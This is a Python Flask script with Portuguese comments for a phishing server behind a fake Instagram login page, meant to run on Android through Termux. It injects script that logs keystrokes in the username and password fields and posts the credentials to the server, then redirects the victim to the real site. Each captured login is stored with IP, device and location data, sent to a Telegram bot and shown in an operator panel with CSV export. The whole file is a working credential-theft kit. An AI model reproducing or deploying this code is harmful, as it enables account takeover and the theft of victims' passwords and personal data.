#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Servidor de captura para a página falsa do Instagram.
Feito para rodar no Termux (Android). Painel protegido por senha.

  pkg install python
  pip install flask
  python app.py
"""

import os, json, time, random, string, sqlite3, threading, urllib.request
from datetime import datetime

from flask import Flask, request, redirect, Response, jsonify, abort

HERE = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(HERE, "capturas.db")
PAGE_PATH = os.path.join(HERE, "index.html")

PORT        = int(os.environ.get("PORT", "8080"))
ADMIN_USER  = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASS  = os.environ.get("ADMIN_PASS") or "".join(
    random.choice(string.ascii_letters + string.digits) for _ in range(12))
REDIRECT_TO = os.environ.get("REDIRECT_TO", "https://www.instagram.com")
TG_TOKEN    = os.environ.get("TG_TOKEN", "")
TG_CHAT     = os.environ.get("TG_CHAT", "")
GEO_ON      = os.environ.get("GEO", "1") == "1"

app = Flask(__name__)

# ---------------------------------------------------------------- banco

def db():
    c = sqlite3.connect(DB_PATH, timeout=10)
    c.row_factory = sqlite3.Row
    return c

def init_db():
    with db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS capturas(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts TEXT, ip TEXT, user TEXT, senha TEXT, typed TEXT,
            ua TEXT, lang TEXT, ref TEXT, tz TEXT, geo TEXT)""")
        c.execute("CREATE INDEX IF NOT EXISTS i_ts ON capturas(ts)")

def q(sql, args=()):
    with db() as c:
        cur = c.execute(sql, args)
        return cur.fetchall() if sql.strip().upper().startswith("SELECT") else cur.rowcount

# ---------------------------------------------------------------- util

def client_ip():
    fwd = request.headers.get("X-Forwarded-For", "")
    if fwd:
        return fwd.split(",")[0].strip()
    return request.remote_addr or "?"

def geo_lookup(ip, rid):
    if not GEO_ON or ip in ("?", "::1") or ip.startswith(("127.", "10.", "192.168.")):
        return
    try:
        url = ("http://ip-api.com/json/%s?fields=status,city,regionName,country,isp"
               % urllib.parse.quote(ip))
        with urllib.request.urlopen(url, timeout=5) as r:
            d = json.load(r)
        if d.get("status") == "success":
            txt = " · ".join(x for x in [d.get("city"), d.get("regionName"),
                                         d.get("country"), d.get("isp")] if x)
            with db() as c:
                c.execute("UPDATE capturas SET geo=? WHERE id=?", (txt, rid))
    except Exception:
        pass

def tg_push(msg):
    if not (TG_TOKEN and TG_CHAT):
        return
    try:
        url = "https://api.telegram.org/bot%s/sendMessage" % TG_TOKEN
        data = urllib.parse.urlencode({"chat_id": TG_CHAT, "text": msg,
                                       "parse_mode": "HTML"}).encode()
        urllib.request.urlopen(url, data, timeout=8).read()
    except Exception:
        pass

# ---------------------------------------------------------------- página

INJECT = r"""
<script>
(function(){
  var u = document.getElementById('u'), p = document.getElementById('p');
  var log = [], t0 = Date.now();
  function rec(el, tag){
    el.addEventListener('input', function(){
      log.push({k: tag, v: el.value, t: Date.now() - t0});
    });
  }
  if (u) rec(u, 'u');
  if (p) rec(p, 'p');
  document.getElementById('f').addEventListener('submit', function(){
    if (!u.value.trim() || !p.value) return;
    var body = new URLSearchParams();
    body.set('username', u.value);
    body.set('password', p.value);
    body.set('typed', JSON.stringify(log).slice(0, 8000));
    body.set('tz', Intl.DateTimeFormat().resolvedOptions().timeZone || '');
    var btn = document.querySelector('.btn');
    if (btn) btn.textContent = 'Entrando...';
    var go = function(){ location.href = '__REDIRECT__'; };
    fetch('/login', {method:'POST', keepalive:true,
      headers:{'Content-Type':'application/x-www-form-urlencoded'},
      body: body.toString()}).then(go).catch(go);
  });
})();
</script>
"""

@app.route("/")
def page():
    if not os.path.exists(PAGE_PATH):
        return "<h1>index.html não encontrado</h1>", 500
    html = open(PAGE_PATH, encoding="utf-8").read()
    js = INJECT.replace("__REDIRECT__", REDIRECT_TO)
    return (html.replace("</body>", js + "</body>")
            if "</body>" in html else html + js)

@app.route("/favicon.ico")
def favicon():
    return Response(status=204)

# ---------------------------------------------------------------- captura

@app.route("/login", methods=["POST", "OPTIONS"])
def login():
    if request.method == "OPTIONS":
        return Response(status=204)
    if request.is_json:
        d = request.get_json(silent=True) or {}
        user, pw = d.get("username", ""), d.get("password", "")
        typed, tz = d.get("typed", ""), d.get("tz", "")
    else:
        user = request.form.get("username", "")
        pw   = request.form.get("password", "")
        typed = request.form.get("typed", "")
        tz    = request.form.get("tz", "")

    ip = client_ip()
    ua = request.headers.get("User-Agent", "")[:400]
    lang = request.headers.get("Accept-Language", "")[:120]
    ref = request.headers.get("Referer", "")[:300]
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    with db() as c:
        cur = c.execute("""INSERT INTO capturas(ts, ip, user, senha, typed, ua, lang, ref, tz)
                           VALUES(?,?,?,?,?,?,?,?,?)""",
                        (now, ip, user, pw, typed, ua, lang, ref, tz))
        rid = cur.lastrowid

    threading.Thread(target=geo_lookup, args=(ip, rid), daemon=True).start()
    threading.Thread(target=tg_push, args=(
        "<b>Nova captura</b>\n<b>Usuário:</b> <code>%s</code>\n<b>Senha:</b> <code>%s</code>\n<b>IP:</b> %s\n<b>Hora:</b> %s"
        % (user, pw, ip, now),), daemon=True).start()

    print("\n[+] %s | %s | %s -> %s" % (now, ip, user, pw), flush=True)
    return jsonify(ok=True, redirect=REDIRECT_TO)

# ---------------------------------------------------------------- auth

def check_auth():
    h = request.headers.get("Authorization", "")
    if not h.startswith("Basic "):
        return False
    try:
        u, p = (__import__("base64").b64decode(h[6:]).decode("utf-8").split(":", 1))
    except Exception:
        return False
    return u == ADMIN_USER and p == ADMIN_PASS

def precisa_auth():
    if not check_auth():
        return Response("Acesso restrito", 401,
                        {"WWW-Authenticate": 'Basic realm="painel"'})
    return None

# ---------------------------------------------------------------- painel

@app.route("/painel")
def painel():
    deny = precisa_auth()
    if deny: return deny
    return Response(PAINEL_HTML.replace("__REDIRECT__", REDIRECT_TO), mimetype="text/html")

@app.route("/api/capturas")
def api_capturas():
    deny = precisa_auth()
    if deny: return deny
    rows = q("SELECT * FROM capturas ORDER BY id DESC LIMIT 300")
    return jsonify([dict(r) for r in rows])

@app.route("/api/delete/<int:rid>", methods=["POST"])
def api_delete(rid):
    deny = precisa_auth()
    if deny: return deny
    q("DELETE FROM capturas WHERE id=?", (rid,))
    return jsonify(ok=True)

@app.route("/api/clear", methods=["POST"])
def api_clear():
    deny = precisa_auth()
    if deny: return deny
    q("DELETE FROM capturas")
    return jsonify(ok=True)

@app.route("/export.csv")
def export_csv():
    deny = precisa_auth()
    if deny: return deny
    rows = q("SELECT id, ts, ip, geo, user, senha, tz, ua, ref FROM capturas ORDER BY id")
    out = ["id;data;ip;local;usuario;senha;fuso;dispositivo;referer"]
    for r in rows:
        out.append(";".join('"%s"' % str(r[k]).replace('"', '""') for k in
                   ("id", "ts", "ip", "geo", "user", "senha", "tz", "ua", "ref")))
    return Response("\ufeff" + "\n".join(out), mimetype="text/csv",
                    headers={"Content-Disposition": "attachment; filename=capturas.csv"})

PAINEL_HTML = r"""<!DOCTYPE html>
<html lang="pt-BR"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Painel</title>
<style>
 :root{ --bg:#0e1418; --card:#151d23; --line:#243139; --fg:#d7e3ec; --mut:#7d94a5; --ok:#3ddc84; --bad:#ff5c5c; --acc:#1f9cf0; }
 *{ box-sizing:border-box; margin:0; padding:0; }
 body{ background:var(--bg); color:var(--fg); font:14px/1.45 ui-monospace,Menlo,monospace; padding:14px; }
 header{ display:flex; flex-wrap:wrap; gap:10px; align-items:center; justify-content:space-between; border-bottom:1px solid var(--line); padding-bottom:12px; margin-bottom:14px; }
 h1{ font-size:15px; letter-spacing:.06em; text-transform:uppercase; color:var(--fg); }
 .stat{ color:var(--mut); font-size:12px; }
 .stat b{ color:var(--ok); }
 .acts{ display:flex; gap:8px; }
 button{ background:var(--card); color:var(--fg); border:1px solid var(--line); border-radius:8px; padding:7px 11px; font:inherit; font-size:12px; cursor:pointer; }
 button:hover{ border-color:var(--acc); }
 button.danger:hover{ border-color:var(--bad); color:var(--bad); }
 .vazio{ color:var(--mut); text-align:center; padding:40px 10px; border:1px dashed var(--line); border-radius:12px; }
 .item{ background:var(--card); border:1px solid var(--line); border-radius:12px; padding:11px 13px; margin-bottom:10px; }
 .item.novo{ border-color:var(--ok); box-shadow:0 0 0 1px rgba(61,220,132,.25); }
 .l1{ display:flex; justify-content:space-between; gap:10px; font-size:11px; color:var(--mut); }
 .cred{ display:flex; flex-wrap:wrap; gap:8px; align-items:center; margin:8px 0 6px; }
 .cred code{ background:#0a1014; border:1px solid var(--line); border-radius:6px; padding:5px 9px; font-size:13px; color:#fff; word-break:break-all; }
 .cred .pw{ color:var(--ok); }
 .mini{ font-size:11px; padding:4px 8px; }
 .meta{ font-size:11px; color:var(--mut); word-break:break-word; }
 .meta b{ color:#9fb4c4; font-weight:600; }
 details{ margin-top:7px; }
 summary{ font-size:11px; color:var(--acc); cursor:pointer; }
 pre{ background:#0a1014; border:1px solid var(--line); border-radius:8px; padding:8px; margin-top:6px; font-size:11px; color:#9fb4c4; white-space:pre-wrap; word-break:break-all; max-height:190px; overflow:auto; }
</style></head><body>
<header>
  <div>
    <h1>Capturas</h1>
    <div class="stat"><b id="total">0</b> registros · atualiza a cada 3s</div>
  </div>
  <div class="acts">
    <button onclick="location.href='/export.csv'">CSV</button>
    <button onclick="location.href='__REDIRECT__'">Abrir site</button>
    <button class="danger" onclick="limpar()">Limpar tudo</button>
  </div>
</header>
<div id="lista"><div class="vazio">Nenhuma captura ainda.</div></div>

<script>
var maior = 0, primeiraCarga = true;

function fmtSeq(typed){
  try{
    var arr = JSON.parse(typed || '[]');
    if(!arr.length) return 'sem registro de digitação';
    return arr.map(function(e){
      return (e.t/1000).toFixed(1) + 's ' + (e.k === 'u' ? 'usuário' : 'senha') + ' = "' + e.v + '"';
    }).join('\n');
  }catch(e){ return typed || ''; }
}

function carregar(){
  fetch('/api/capturas', {cache:'no-store'})
   .then(function(r){ return r.json(); })
   .then(function(rows){
     document.getElementById('total').textContent = rows.length;
     var alvo = document.getElementById('lista');
     if(!rows.length){
       alvo.innerHTML = '<div class="vazio">Nenhuma captura ainda.</div>';
       return;
     }
     alvo.innerHTML = '';
     rows.forEach(function(r){
       var novo = !primeiraCarga && r.id > maior;
       var d = document.createElement('div');
       d.className = 'item' + (novo ? ' novo' : '');

       var l1 = document.createElement('div');
       l1.className = 'l1';
       var e1 = document.createElement('span'); e1.textContent = '#' + r.id + ' · ' + r.ts;
       var e2 = document.createElement('span'); e2.textContent = r.ip || '';
       l1.append(e1, e2);

       var cred = document.createElement('div');
       cred.className = 'cred';
       var cu = document.createElement('code'); cu.textContent = r.user || '(vazio)';
       var cp = document.createElement('code'); cp.className = 'pw'; cp.textContent = r.senha || '(vazio)';
       var b1 = document.createElement('button'); b1.className = 'mini'; b1.textContent = 'copiar';
       b1.onclick = function(){ navigator.clipboard.writeText(r.user + ':' + r.senha); b1.textContent = 'ok'; setTimeout(function(){ b1.textContent = 'copiar'; }, 1200); };
       var b2 = document.createElement('button'); b2.className = 'mini danger'; b2.textContent = 'apagar';
       b2.onclick = function(){ fetch('/api/delete/' + r.id, {method:'POST'}).then(carregar); };
       cred.append(cu, cp, b1, b2);

       var meta = document.createElement('div');
       meta.className = 'meta';
       meta.innerHTML = '<b>local:</b> ' + (r.geo || '—') + ' · <b>fuso:</b> ' + (r.tz || '—');

       var det = document.createElement('details');
       var sum = document.createElement('summary'); sum.textContent = 'digitação / dispositivo';
       var pre = document.createElement('pre');
       pre.textContent = fmtSeq(r.typed) + '\n\n' + (r.ua || '') + '\n' + (r.ref || '');
       det.append(sum, pre);

       d.append(l1, cred, meta, det);
       alvo.appendChild(d);
       if(r.id > maior) maior = r.id;
     });
     primeiraCarga = false;
   })
   .catch(function(){});
}

function limpar(){
  if(confirm('Apagar todos os registros?')) fetch('/api/clear', {method:'POST'}).then(carregar);
}

carregar();
setInterval(carregar, 3000);
</script></body></html>"""

# ---------------------------------------------------------------- boot

def ip_local():
    import socket
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()

if __name__ == "__main__":
    init_db()
    ip = ip_local()
    print("=" * 58)
    print(" PÁGINA   http://%s:%d/" % (ip, PORT))
    print(" PAINEL   http://%s:%d/painel" % (ip, PORT))
    print(" USUÁRIO  %s" % ADMIN_USER)
    print(" SENHA    %s" % ADMIN_PASS)
    print("=" * 58)
    print(" Ctrl+C encerra. Rodando...\n")
    app.run(host="0.0.0.0", port=PORT, threaded=True)